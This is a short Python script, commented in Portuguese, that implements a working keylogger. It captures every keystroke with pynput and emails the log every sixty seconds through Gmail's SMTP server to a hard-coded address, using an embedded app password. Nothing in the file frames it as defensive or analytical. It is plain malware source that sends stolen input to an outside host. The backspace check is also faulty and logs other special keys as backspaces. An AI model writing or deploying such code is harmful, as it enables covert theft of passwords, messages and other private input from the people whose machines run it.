from pynput import keyboard
import smtplib 
from email.mime.text import MIMEText
from threading import Timer

log = ""

#Configurações de E-mail
EMAIL_ORIGEM = "cibersecuritymrrobot@gmail.com"
EMAIL_DESTINO = "cibersecuritymrrobot@gmail.com"
SENHA_EMAIL= "dvkz cvyf zyub cynl"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)

        log = ""

    #Agendar envio a cada 60s
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log+=" "
        elif key == keyboard.Key.enter:
            log+= "\n"
        elif keyboard.Key.backspace:
            log+="[<]"
        else:
            pass # ignorar control, shift, etc...

# Inicia o keylogger e o envio automático

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()



